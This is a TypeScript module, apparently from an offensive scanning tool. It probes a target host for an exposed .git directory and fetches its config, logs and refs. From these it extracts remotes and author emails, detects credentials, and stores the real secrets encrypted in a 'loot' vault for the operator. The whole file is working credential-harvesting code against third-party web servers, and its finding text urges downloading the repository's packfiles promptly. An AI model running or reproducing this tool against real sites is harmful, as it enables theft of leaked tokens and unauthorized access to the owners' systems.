/**
 * Exposed-.git metadata recovery.
 *
 * Fetches a bounded set of public `.git` files (HEAD, config, logs, packed
 * refs, branch ref) and extracts remotes, authors and credential-shaped
 * material. It does not download loose objects or reconstruct the repository;
 * it recovers the metadata that most often leaks tokens and internal URLs.
 */
import { prisma } from "../db";
import { detectSecrets } from "../scanners/secrets";
import { accessFingerprint, sealSecret } from "../campaigns/vault";
import { recordDetectedSecret } from "../loot/credentials";
import { fetchPublicBuffer } from "../util/public-fetch";

const MAX_BYTES = 256 * 1024;
const TIMEOUT_MS = 8_000;
const MAX_FILES = 7;
const MAX_SECRETS = 25;

const GIT_PATHS = [
  "/.git/config",
  "/.git/logs/HEAD",
  "/.git/packed-refs",
  "/.git/COMMIT_EDITMSG",
  "/.git/description",
];

type GitFile = { path: string; text: string };

async function fetchGitFile(base: string, gitPath: string): Promise<string | null> {
  const fetched = await fetchPublicBuffer(`${base}${gitPath}`, { maxBytes: MAX_BYTES, timeoutMs: TIMEOUT_MS });
  return fetched ? fetched.buffer.toString("utf8") : null;
}

function maskRemote(raw: string): string {
  try {
    const url = new URL(raw);
    if (url.username || url.password) {
      url.username = "***";
      url.password = "***";
    }
    return url.toString().slice(0, 300);
  } catch {
    return raw.slice(0, 300);
  }
}

export type GitRecoveryResult = {
  exposed: boolean;
  base: string | null;
  files: string[];
  remotes: string[];
  authors: number;
  commits: number;
  secrets: number;
  findingId: string | null;
  note: string;
};

export async function recoverGitMetadata(input: {
  hostname: string;
  scanId: string;
  userId: string;
}): Promise<GitRecoveryResult> {
  let base = "";
  let head = "";
  for (const candidate of [`https://${input.hostname}`, `http://${input.hostname}`]) {
    const text = await fetchGitFile(candidate, "/.git/HEAD");
    if (text && (/^ref:\s+refs\//m.test(text) || /^[0-9a-f]{40}\s*$/im.test(text.trim()))) {
      base = candidate;
      head = text.trim().slice(0, 200);
      break;
    }
  }
  if (!base) {
    return {
      exposed: false, base: null, files: [], remotes: [], authors: 0, commits: 0,
      secrets: 0, findingId: null, note: "No readable .git/HEAD was found over HTTPS or HTTP.",
    };
  }

  const branch = /ref:\s+refs\/heads\/([A-Za-z0-9._/-]+)/.exec(head)?.[1] ?? "";
  const files: GitFile[] = [{ path: "/.git/HEAD", text: head }];
  const paths = [...GIT_PATHS, ...(branch ? [`/.git/refs/heads/${branch}`] : [])].slice(0, MAX_FILES - 1);
  for (const gitPath of paths) {
    const text = await fetchGitFile(base, gitPath);
    if (text) files.push({ path: gitPath, text });
  }

  const config = files.find((file) => file.path === "/.git/config")?.text ?? "";
  const remotes = [...config.matchAll(/url\s*=\s*(\S+)/gi)].map((match) => maskRemote(match[1]!)).slice(0, 10);
  const log = files.find((file) => file.path === "/.git/logs/HEAD")?.text ?? "";
  const authorEmails = new Set(
    [...log.matchAll(/<([^<>@\s]+@[^<>\s]+)>/g)].map((match) => match[1]!.toLowerCase()),
  );
  const commits = (log.match(/^[0-9a-f]{40}\s/mg) ?? []).length;
  const packed = files.find((file) => file.path === "/.git/packed-refs")?.text ?? "";
  const packedRefs = (packed.match(/^[0-9a-f]{40}\s+refs\//mg) ?? []).length;

  const unique = new Map<string, ReturnType<typeof detectSecrets>[number]>();
  for (const file of files) {
    for (const detected of detectSecrets(file.text)) {
      if (!unique.has(detected.masked)) unique.set(detected.masked, detected);
    }
  }
  const found = [...unique.values()].slice(0, MAX_SECRETS);

  let stored = 0;
  for (const detected of found) {
    try {
      const fingerprint = accessFingerprint(detected.detectorId, "", detected.secret);
      const exists = await prisma.harvestedSecret.findUnique({
        where: { userId_detectorId_fingerprint: { userId: input.userId, detectorId: detected.detectorId, fingerprint } },
        select: { id: true },
      });
      if (exists) continue;
      await prisma.harvestedSecret.create({
        data: {
          userId: input.userId,
          scanId: input.scanId,
          sourceUrl: `${base}/.git/config`,
          detectorId: detected.detectorId,
          provider: detected.provider,
          label: detected.label,
          type: detected.type,
          masked: detected.masked,
          fingerprint,
          ciphertext: sealSecret(detected.secret),
          validationStatus: "UNVALIDATED",
        },
      });
      await recordDetectedSecret({ userId: input.userId, sourceKind: "GIT", sourceUrl: `${base}/.git/config`, detected }).catch(() => false);
      stored++;
    } catch {
      /* vault unavailable or duplicate race; evidence still carries the masks */
    }
  }

  const evidence = [
    `Exposed .git metadata at ${base}`,
    `HEAD: ${head}`,
    `Files read: ${files.map((file) => file.path).join(", ")}`,
    `Commits in logs: ${commits}; packed refs: ${packedRefs}`,
    `Author emails: ${authorEmails.size}`,
    remotes.length ? `Remotes:\n${remotes.map((remote) => `  - ${remote}`).join("\n")}` : "Remotes: none in config",
    found.length ? `Credential-shaped material:\n${found.map((s) => `  - [${s.provider}] ${s.label}: ${s.masked}`).join("\n")}` : "Credential-shaped material: none detected",
  ].join("\n").slice(0, 4_000);

  const finding = await prisma.finding.create({
    data: {
      scanId: input.scanId,
      severity: found.length ? "HIGH" : "MEDIUM",
      category: "Exposure",
      title: `Exposed .git metadata (${input.hostname})`,
      description:
        "The webroot serves .git metadata. Remotes, commit authors and sometimes embedded tokens are readable. " +
        "Download loose objects/packfiles promptly if the repository is sensitive, and rotate any leaked credentials.",
      evidence,
    },
    select: { id: true },
  });

  return {
    exposed: true,
    base,
    files: files.map((file) => file.path),
    remotes,
    authors: authorEmails.size,
    commits,
    secrets: found.length,
    findingId: finding.id,
    note: stored ? `${stored} secret(s) stored in the vault.` : "No new secrets were stored.",
  };
}
